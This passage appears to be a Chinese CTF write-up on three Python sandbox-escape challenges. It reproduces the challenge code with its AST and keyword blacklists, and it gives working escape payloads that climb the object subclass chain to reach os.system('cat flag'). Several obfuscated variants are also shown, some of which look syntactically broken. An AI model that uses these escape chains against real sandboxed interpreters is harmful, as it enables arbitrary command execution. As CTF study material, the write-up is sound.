         ..........:77$$$$$$$
  .77777777777777777$$$$$$$$$.=======.
 777777777777777777$$$$$$$$$$.========
7777777777777777$$$$$$$$$$$$$.=========
77777777777777$$$$$$$$$$$$$$$.=========
777777777777$$$$$$$$$$$$$$$$ :========+.
77777777777$$$$$$$$$$$$$$+..=========++~
777777777$$..~=====================+++++
77777777$~.~~~~=~=================+++++.
777777$$$.~~~===================+++++++.
77777$$$$.~~==================++++++++:
 7$$$$$$$.==================++++++++++.
 .,$$$$$$.================++++++++++~.
         .=========~.........
         .=============++++++
         .===========+++..+++
         .==========+++.  .++
          ,=======++++++,,++,
          ..=====+++++++++=.
                ..~+=...
""".strip('\n')
# TODO: Filter out more dangerous operations
FORBIDDEN = [
    ast.Import,
    ast.ImportFrom,
    ast.ClassDef,
    ast.Assign,
]
def check(c):
    c = ast.parse(c, mode='exec')
    for i in ast.walk(c):
        if type(i) in FORBIDDEN:
            return False
    return True
print(BANNER)
code = input("Enter base64 encoded code: ")
code = base64.b64decode(code.strip()).decode("utf-8")
if len(code) > 0x1000:
    print("Code too long")
    exit()
if not check(code):
    print("Forbidden operation detected")
    exit()
try:
    code = compile(code, '<CNSS>', 'exec')
    exec(code, {'__builtins__': {}})
except:
    ...
```

`nc 156.238.233.117 47800`
经典`exec`，无回显

```bash
基于 AST 的沙箱
ast.Import: 表示一个import语句(import os)
ast.ImportFrom: 表示一个from…import…语句
ast.ClassDef: 表示一个类定义 (class A:)
ast.Assign: 表示一个赋值语句(a=1,a=b)

compile() 函数是一个内置函数，它可以将源码编译为代码或 AST 对象
编译的源码可以是普通的 Python 代码，也可以是 AST 对象
如果它是一个普通的 Python 代码，那么它必须是一个字符串
如果它是一个 AST 对象，那么它将被编译为一个代码对象

eval 与 exec 的区别再于 exec 允许 \n 和 ； 进行换行，而 eval 不允许。并且 exec 不会将结果输出出来，而 eval 会
eval 无法直接达到执行多行代码的效果，使用 compile 函数并传入 exec 模式就能够实现

__builtins__：包含当前运行环境中默认的所有函数与类

它们都可以对命名空间进行限制，这里 {'__builtins__': {}} 直接将命名空间置空，这样就使得内置的函数都无法使用
```

这样无法导入模块

[https://dummykitty.github.io/python/2023/05/29/python-沙箱逃逸原理.html#exec-函数](https://dummykitty.github.io/python/2023/05/29/python-%E6%B2%99%E7%AE%B1%E9%80%83%E9%80%B8%E5%8E%9F%E7%90%86.html#exec-%E5%87%BD%E6%95%B0)

<https://zhuanlan.zhihu.com/p/578966149>

<https://jbnrz.com.cn/index.php/2024/05/19/pyjail/>

[https://www.viewofthai.link/2023/05/11/python-沙箱逃逸/](https://www.viewofthai.link/2023/05/11/python-%E6%B2%99%E7%AE%B1%E9%80%83%E9%80%B8/)

<https://xz.aliyun.com/t/12647?time__1311=GqGxuDRiYiwxlrzG7DyGQG8D909mL6o3x#toc-22>
学习到了还是通过`SSTI`的本质原理：继承关系逃逸

```py
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if x.__name__=="_wrap_close"][0]["system"]("cat flag")

[i for i in ''.__class__.__mro__[-1].__subclasses__() if i.__name__ == "_wrap_close"][0].__init__.__globals__['system']('cat flag')
```

`CNSS{a7_e4sy_p5_ja1l}`
考点`pyjail继承链逃逸`

## ⛓️ jailbreak-again()

`nc 156.238.233.117 47801`

```py
# FROM python:3.12.3-alpine
import base64
import ast
BANNER = '''
          .?77777777777777$.
          777..777777777777$+
         .77    7777777777$$$
         .777 .7777777777$$$$
         .7777777777777$$$$$$
         ..........:77$$$$$$$
  .77777777777777777$$$$$$$$$.=======.
 777777777777777777$$$$$$$$$$.========
7777777777777777$$$$$$$$$$$$$.=========
77777777777777$$$$$$$$$$$$$$$.=========
777777777777$$$$$$$$$$$$$$$$ :========+.
77777777777$$$$$$$$$$$$$$+..=========++~
777777777$$..~=====================+++++
77777777$~.~~~~=~=================+++++.
777777$$$.~~~===================+++++++.
77777$$$$.~~==================++++++++:
 7$$$$$$$.==================++++++++++.
 .,$$$$$$.================++++++++++~.
         .=========~.........
         .=============++++++
         .===========+++..+++
         .==========+++.  .++
          ,=======++++++,,++,
          ..=====+++++++++=.
                ..~+=...
'''.strip('\n')
# TODO: Filter out more dangerous operations
FORBIDDEN_AST = [
    ast.Import,
    ast.ImportFrom,
    ast.ClassDef,
    ast.Assign,
    ast.Eq,
]
FORBIDDEN_PATTERNS = ['"', '\'', '__', '[', ']', 'class', 'global', 'import', 'system']
def check(c):
    if len(c) > 1000:
        print('Code too long')
        exit(0)
    for ch in FORBIDDEN_PATTERNS:
        if ch in c:
            print('Forbidden character found')
            exit(0)
    try:
        c = ast.parse(c, '<CNSS>', 'exec')
    except:
        print('Syntax error')
        exit(0)
    for i in ast.walk(c):
        if type(i) in FORBIDDEN_AST:
            print('Forbidden operation found')
            exit(0)
print(BANNER)
code = input('Enter base64 encoded code: ')
code = base64.b64decode(code.strip()).decode('utf-8')
check(code)
try:
    code = compile(code, '<CNSS>', 'exec')
    exec(code, {'__builtins__': {}})
except:
    ...
```

进阶版多了`ast.Eq`，顾名思义把我们的`==`ban了
还多了黑名单`" ' __ [ ] class global import system`

```py
[ x.__init__.__globals__ for x in ().__class__.__base__.__subclasses__() if "_wrap_close" in x.__name__ ][0]["system"]("cat flag")

［x［str(\137\137\151\156\151\164\137\137)］［str(\137\137\147\154\157\142\141\154\163\137\137)］ for x in ()［str(\137\137\143\154\141\163\163\137\137)］［str(\137\137\142\141\163\145\137\137)］［str(\137\137\163\165\142\143\154\141\163\163\145\163\137\137)］() if chr(95)+chr(119)+chr(114)+chr(97)+chr(112)+chr(95)+chr(99)chr(108)+chr(111)+chr(115)+chr(101) in x［str(\137\137\156\141\155\145\137\137)］］pop(0)(chr(115)+chr(121)chr(115)+chr(116)+chr(101)+chr(109))(chr(99)+chr(97)+chr(116)+chr(32)+chr(102)+chr(108)+chr(97)+chr(103))

[x["\137\137\151\156\151\164\137\137"]["\137\137\147\154\157\142\141\154\163\137\137"] for x in ()["\137\137\143\154\141\163\163\137\137"]["\137\137\142\141\163\145\137\137"]["\137\137\163\165\142\143\154\141\163\163\145\163\137\137"]() if chr(95)+chr(119)+chr(114)+chr(97)+chr(112)+chr(95)+chr(99)chr(108)+chr(111)+chr(115)+chr(101) in x["\137\137\156\141\155\145\137\137"]]pop(0)(chr(115)+chr(121)chr(115)+chr(116)+chr(101)+chr(109))(chr(99)+chr(97)+chr(116)+chr(32)+chr(102)+chr(108)+chr(97)+chr(103))
```

<https://xz.aliyun.com/t/12303>
[https://www.tr0y.wang/2019/05/06/Python沙箱逃逸经验总结/](https://www.tr0y.wang/2019/05/06/Python%E6%B2%99%E7%AE%B1%E9%80%83%E9%80%B8%E7%BB%8F%E9%AA%8C%E6%80%BB%E7%BB%93/)
<https://lazzzaro.github.io/2020/05/15/web-SSTI/>
<https://www.cnblogs.com/mumuhhh/p/17811377.html>
<https://xz.aliyun.com/t/12647>
然后，又没时间看了，无后续++

## ⛓️ jailbreak-again-and-again()

`nc 156.238.233.117 47802`

```py
# FROM python:3.12.3-alpine
import base64
import ast
BANNER = '''
          .?77777777777777$.
          777..777777777777$+
         .77    7777777777$$$
         .777 .7777777777$$$$
         .7777777777777$$$$$$
         ..........:77$$$$$$$
  .77777777777777777$$$$$$$$$.=======.
 777777777777777777$$$$$$$$$$.========
7777777777777777$$$$$$$$$$$$$.=========
77777777777777$$$$$$$$$$$$$$$.=========
777777777777$$$$$$$$$$$$$$$$ :========+.
77777777777$$$$$$$$$$$$$$+..=========++~
777777777$$..~=====================+++++
77777777$~.~~~~=~=================+++++.
777777$$$.~~~===================+++++++.
77777$$$$.~~==================++++++++:
 7$$$$$$$.==================++++++++++.
 .,$$$$$$.================++++++++++~.
         .=========~.........
         .=============++++++
         .===========+++..+++
         .==========+++.  .++
          ,=======++++++,,++,
          ..=====+++++++++=.
                ..~+=...
'''.strip('\n')
# Enough ?
FORBIDDEN_AST = [
    ast.Import,
    ast.ImportFrom,
    ast.ClassDef,
    ast.FunctionDef,
    ast.Assign,
    ast.Eq,
    ast.Add,
    ast.Mult,
    ast.Mod,
    ast.Assert,
    ast.Compare,
    ast.AugAssign,
    ast.AnnAssign,
    ast.Call,
]
FORBIDDEN_PATTERNS = ['"', '\'', '__', '\\', 'class']
def check(c):
    if len(c) > 0x100:
        print('Code too long')
        exit(0)
    for ch in FORBIDDEN_PATTERNS:
        if ch in c:
            print('Forbidden pattern found')
            exit(0)
    try:
        code.encode('latin1')
    except:
        print('Invalid encoding')
        exit(0)
    try:
        c = ast.parse(c, '<CNSS>', 'exec')
    except:
        print('Syntax error')
        exit(0)
    for i in ast.walk(c):
        if type(i) in FORBIDDEN_AST:
            print('Forbidden operation found')
            exit(0)
print(BANNER)
code = input('Enter base64 encoded code: ')
code = base64.b64decode(code.strip()).decode('utf-8')
check(code)
try:
    code = compile(code, '<CNSS>', 'exec')
    exec(code, {'__builtins__': {}})
except:
    ...
```

无后续++
